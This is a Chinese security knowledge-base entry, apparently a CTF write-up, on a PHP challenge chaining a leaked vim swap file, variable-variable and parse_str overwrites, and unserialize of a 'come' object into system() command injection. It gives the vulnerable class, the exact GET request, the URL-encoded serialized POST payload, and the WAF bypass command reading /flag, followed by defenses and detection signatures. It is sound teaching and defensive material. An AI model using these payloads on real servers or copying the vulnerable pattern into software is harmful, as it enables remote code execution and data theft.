---
id: web-php-deserialization-swp-backup-dollarkey-parse-str-unserialize-wakeup-waf-cmd
title: vim 交换文件 .index.php.swp 泄露源码后的 PHP 反序列化链：首个 GET 参数 $$key 变量变量 + parse_str 二次解析过 var/bbb/ccc 等值检查，unserialize 触发 __destruct call_user_func_array → echo() → system() 命令注入（__wakeup WAF 用 flflagag 双写与 $IFS 绕过）
type: scenario
domain: web
path: web/php/deserialization
technique: swp-dollarkey-parse-str-unserialize-wakeup-double-write-ifs-system
tags:
- php
- deserialization
- unserialize
- backup-file
- vim-swap
- variable-variable
- parse-str
- waf-bypass
- command-injection
- wakeup
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:57:35+08:00'
  notes: 已对照原文核对：.index.php.swp 泄露源码、首个 GET 参数 $$key 变量变量、parse_str($_GET['a']) 二次解析（first=doller&a=var=give%26bbb=me%26ccc=flag）、class come 的 __wakeup waf（preg_replace /[<>*;|?\n ]/ + str_replace flag）与 __destruct call_user_func_array→echo→system、flflagag 双写、$IFS 空格绕过以及序列化串长度（s:12/s:10/s:19 与原始 URL 编码 payload 逐段一致），均与原文一致。未实际复现。
url: /docs/web/php/deserialization/web-php-deserialization-swp-backup-dollarkey-parse-str-unserialize-wakeup-waf-cmd/
draft: false
kb_aliases:
- .index.php.swp
- vim 交换文件泄露源码
- $$key 变量变量
- parse_str 二次解析
- var=give bbb=me ccc=flag
- __wakeup WAF 绕过
- flflagag 双写
- $IFS 绕过空格
- call_user_func_array echo system
- come 反序列化
---

## 一句话结论

源码被 `.index.php.swp`（vim 交换文件）泄露：入口先用「首个 GET 参数做 `$$key = $value` 变量变量注册 + `parse_str($_GET['a'])` 二次解析」凑齐 `$var=give / $bbb=me / $ccc=flag` 三重等值检查、抵达 `unserialize($_POST['come'])`，再用序列化 `come` 对象触发 `__destruct` 里的 `call_user_func_array([$this,'echo'], $this->args)` → `echo($host)` → `system("echo $host")` 命令注入；`__wakeup` 的 WAF（preg_replace 删 `[<>*;|?\n ]` + str_replace 删 `flag`）被 `flflagag` 双写还原出 `flag`、`$IFS` 代空格、`&&` 未被过滤绕过，最终命令 `2&&cat$IFS/flflagag`。

## 原理

- **源码泄露**：`http://<target>/.index.php.swp` 是 vim 编辑 index.php 残留的交换文件，可直接下载还原出源码。
- **入口检查链（源码）**：
  ```php
  $first='hi'; $var='var'; $bbb='bbb'; $ccc='ccc'; $i=1;
  foreach($_GET as $key => $value) { if($i===1){ $i++; $$key = $value; } else break; }
  if($first==="doller"){ @parse_str($_GET['a']);
    if($var==="give"){ if($bbb==="me"){ if($ccc==="flag"){ echo "<br>welcome!<br>"; unserialize(@$_POST['come']); } } } }
  ```
  - 第一层：`foreach($_GET ...)` 只取**第一个** GET 参数，`$$key=$value` 把键名当变量名赋值 → 传 `first=doller` 即把 `$first` 覆盖为 `doller`。
  - 第二层：`parse_str($_GET['a'])` 只传一个参数时会把 `a` 的字符串值当查询串解析进当前符号表。`a=var=give%26bbb=me%26ccc=flag` 中 `%26` 在外层 URL 解码后成为 `&`（原始串里没有裸 `&`，不会把外层 query 拆开），于是 parse_str 看到 `var=give&bbb=me&ccc=flag` → 覆盖 `$var/$bbb/$ccc` 通过三重等值检查。
  - 通过后 `unserialize(@$_POST['come'])`，输入可控。
- **反序列化 gadget（class come）**：
  - `__wakeup()` 在 unserialize 时对 `$this->args` 每个值 `trim()` 后过 `waf()`；
  - `waf($str)`：`preg_replace("/[<>*;|?\n ]/","",$str)` 删掉 `< > * ; | ? 换行 空格`，`str_replace('flag','',$str)` 删掉 `flag`（只做一次）；
  - `__destruct()`：`if (in_array($this->method, array("echo"))) call_user_func_array(array($this, $this->method), $this->args);`
  - `echo($host)`：`system("echo $host");`
  → 设 `method=echo`、`args=[0]=<注入串>`，脚本结束时 `system("echo ".$注入串)`。
- **WAF 绕过**：
  - `str_replace('flag','',...)` 只替换一次且无递归 → 双写 `flflagag` 删掉中间 `flag` 后剩 `flag`；
  - 空格被 regex 删掉 → 用 shell 的 `$IFS` 代替空格；
  - regex 未过滤 `&`、`$`、`/`、字母数字 → `&&` 接续命令（`echo 2 && cat /flag`），`2` 作为 echo 的普通参数。
- **序列化串**：私有属性在序列化里写作 `\0come\0method`、`\0come\0args`：
  `O:4:"come":2:{s:12:"\0come\0method";s:4:"echo";s:10:"\0come\0args";a:1:{i:0;s:19:"2&&cat$IFS/flflagag";}}`，URL 编码后 POST 到 `come`。

## 触发条件

- web 目录残留 vim `.swp` 等备份文件可下载得到源码。
- 入口存在 `$$key` 变量变量注册（首个 GET 参数）与 `parse_str` 一参用法，可用二次解析满足变量等值门。
- `unserialize()` 的输入可控；类里存在魔术方法利用链（`__destruct`/`__wakeup` 调 `call_user_func_array`、`system`）。
- WAF 过滤关键字可双写/替代绕过（str_replace 单次替换、空格可用 `$IFS`）。

## 利用步骤

1. 下载 `http://<target>/.index.php.swp` 得到 index.php 源码。
2. 过入口检查：`GET /?first=doller&a=var=give%26bbb=me%26ccc=flag`（首个参数 first=doller 覆盖 `$first`；`a` 的值里 `%26` 解码成 &，parse_str 二次解析出 var/bbb/ccc）。
3. 构造序列化 payload：method=echo、args=[0]=`2&&cat$IFS/flflagag`（对 `flag` 双写、空格换 `$IFS`），URL 编码。
4. POST `come=<urlencoded serialized>` → `__wakeup` 的 waf 后 args[0] 变 `2&&cat$IFS/flflagag` → `__destruct` 调 `system("echo 2&&cat$IFS/flflagag")` → 输出 `/flag` 内容。

## PoC

```php
// 漏洞类（原文）
class come{
    private $method; private $args;
    function __construct($method, $args) { $this->method = $method; $this->args = $args; }
    function __wakeup(){ foreach($this->args as $k => $v) { $this->args[$k] = $this->waf(trim($v)); } }
    function waf($str){ $str=preg_replace("/[<>*;|?\n ]/","",$str); $str=str_replace('flag','',$str); return $str; }
    function echo($host){ system("echo $host"); }
    function __destruct(){ if (in_array($this->method, array("echo"))) { call_user_func_array(array($this, $this->method), $this->args); } }
}
```

```text
GET /?first=doller&a=var=give%26bbb=me%26ccc=flag HTTP/1.1

POST come=O%3A4%3A%22come%22%3A2%3A%7Bs%3A12%3A%22%00come%00method%22%3Bs%3A4%3A%22echo%22%3Bs%3A10%3A%22%00come%00args%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A19%3A%222%26%26cat%24IFS%2Fflflagag%22%3B%7D%7D
```

## 变体与关联

- 关联：[[web-php-var-overwrite-parse-str-querystring-key-check]]（parse_str 变量覆盖）、[[web-php-rce-webshell-extract-parse-str-overwrite-backtick-dshield]]、[[web-php-var-overwrite-extract-get-file-get-contents-empty-loose-compare]]（extract 变量覆盖的一般形态）。
- 变体：WAF 过滤词可换双写/大小写/URL 编码/换行拼接；空格用 `$IFS`、`${IFS}`、`%09`；命令接续用 `&&`、`||`、`$()`（看 regex 漏了哪些字符）；`__wakeup` 里 foreach 按引用时还能改属性结构。
- 边界：`$$key` 用的是首个 GET 参数的**键名**，键名须为合法变量名（first）；parse_str 的 `a` 值里 `&` 要编码为 `%26`；私有属性序列化要写 `\0类名\0属性`；若 magic quotes/引号转义或 addslashes 在 unserialize 前介入需调整。

## 检测与防御

- 防御：web 目录不留 `.swp`/`.bak` 等备份文件；不要对用户输入 `unserialize`（改 json）；类里避免 `call_user_func_array($this->method)`、`system` 这类魔术链；避免 `$$key=`、一参 `parse_str`、`extract` 等动态注册变量的写法。
- 检测：访问 `.swp` 后缀；请求参数出现 `O:4:`、`%00come%00`、`flflagag`、`$IFS`、`parse_str` 特征值。
